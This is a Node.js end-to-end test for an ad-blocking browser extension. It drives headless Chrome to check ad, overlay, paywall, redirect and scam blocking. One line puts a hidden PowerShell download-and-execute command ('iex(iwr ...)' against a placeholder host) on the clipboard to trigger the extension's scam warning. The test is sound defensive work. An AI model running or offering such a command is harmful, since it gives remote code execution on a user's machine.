const { spawn } = require('child_process');
// End-to-end check: loads the extension into a throwaway headless Chrome and replays ad tricks.
// Usage: node test/e2e.js   (needs Google Chrome + python3)
const path = require('path'), os = require('os'), fs = require('fs');
const EXT = path.join(__dirname, '..');
const PROFILE = fs.mkdtempSync(path.join(os.tmpdir(), 'adblock-e2e-'));
const SITE = path.join(__dirname, 'site');
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const chrome = spawn('/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', [
  '--headless=new', '--remote-debugging-pipe', '--enable-unsafe-extension-debugging', `--user-data-dir=${PROFILE}`,
  '--no-first-run', 'about:blank'], { stdio: ['ignore', 'ignore', 'ignore', 'pipe', 'pipe'] });
const http = spawn('python3', ['-m', 'http.server', '8765', '-d', SITE], { stdio: 'ignore' });
const out = chrome.stdio[3], inp = chrome.stdio[4];
let id = 0, buf = ''; const pend = {};
inp.on('data', (d) => { buf += d; let i; while ((i = buf.indexOf('\0')) >= 0) { const m = JSON.parse(buf.slice(0, i)); buf = buf.slice(i + 1); if (pend[m.id]) { pend[m.id](m); delete pend[m.id]; } } });
const send = (method, params = {}, sessionId) => new Promise((r) => { pend[++id] = r; out.write(JSON.stringify({ id, method, params, sessionId }) + '\0'); });
const evalIn = async (sid, expr) => { const m = await send('Runtime.evaluate', { expression: expr, awaitPromise: true, returnByValue: true }, sid); return m.result?.result?.value ?? m.result?.exceptionDetails?.exception?.description ?? JSON.stringify(m.error || m.result); };
const attach = async (targetId) => (await send('Target.attachToTarget', { targetId, flatten: true })).result.sessionId;
const open = async (url) => attach((await send('Target.createTarget', { url })).result.targetId);
(async () => {
  try {
    const load = await send('Extensions.loadUnpacked', { path: EXT });
    if (load.error) throw new Error('loadUnpacked: ' + load.error.message);
    const extId = load.result.id;
    await sleep(2500);
    const sw = (await send('Target.getTargets')).result.targetInfos.find((t) => t.type === 'service_worker' && t.url.startsWith(`chrome-extension://${extId}/`));
    const bg = await attach(sw.targetId);
    console.log('rulesets:', await evalIn(bg, 'chrome.declarativeNetRequest.getEnabledRulesets()'));
    console.log('scripts:', await evalIn(bg, 'chrome.scripting.getRegisteredContentScripts().then(s=>s.map(x=>x.id).join(","))'));
    console.log('sponsors():', await evalIn(bg, 'sponsorSegments("dQw4w9WgXcQ").then(x=>"ok "+JSON.stringify(x).slice(0,80), e=>"ERR "+e)'));
    console.log('errors in SW so far: none if above ran');

    const p = await open('http://localhost:8765/test.html');
    await sleep(3000);
    console.log('page R:', await evalIn(p, 'JSON.stringify(R)'));
    console.log('overlay removed:', await evalIn(p, '!ov.isConnected'));
    console.log('wall removed:', await evalIn(p, '!document.getElementById("wall")'));
    console.log('cookie banner:', await evalIn(p, 'R.cookie || "not clicked"'));
    console.log('form submit -> still on page:', await evalIn(p, '(document.querySelector("form").submit(), location.href)'));
    await evalIn(p, 'navigator.clipboard.writeText("powershell -w hidden iex(iwr http://x)").catch(()=>{})');
    console.log('scam warning shown:', await evalIn(p, '!!document.querySelector("adblock-scam-warning")'));
    await evalIn(p, 'window.armRedirect = true');
    await send('Input.dispatchMouseEvent', { type: 'mousePressed', x: 400, y: 400, button: 'left', clickCount: 1 }, p);
    await send('Input.dispatchMouseEvent', { type: 'mouseReleased', x: 400, y: 400, button: 'left', clickCount: 1 }, p);
    await sleep(1500);
    console.log('redirect -> location:', await evalIn(p, 'location.href'));
    const targets = (await send('Target.getTargets')).result.targetInfos;
    console.log('example.com tabs opened:', targets.filter((t) => t.url.includes('example.com')).length);
    console.log('badge/popup count:', await evalIn(bg, 'chrome.storage.session.get(null).then(JSON.stringify)'));

    const y = await open('https://www.youtube.com/watch?v=jNQXAC9IVRw');
    await sleep(7000);
    console.log('youtube:', await evalIn(y, 'JSON.stringify({guard: !!Object.getOwnPropertyDescriptor(window,"ytInitialPlayerResponse")?.set, hasVideo: !!window.ytInitialPlayerResponse?.videoDetails, adPlacements: !!window.ytInitialPlayerResponse?.adPlacements, adCss: (()=>{const e=document.createElement("ytd-ad-slot-renderer");document.body.appendChild(e);const d=getComputedStyle(e).display;e.remove();return d})()})'));
  } catch (e) { console.error('TEST ERROR', e.message); }
  chrome.kill(); http.kill();
  fs.rmSync(path.join(EXT, '_metadata'), { recursive: true, force: true }); // Chrome writes this into the extension folder
  try { fs.rmSync(PROFILE, { recursive: true, force: true, maxRetries: 10, retryDelay: 300 }); } catch {} // Chrome may still be closing
  process.exit(0);
})();
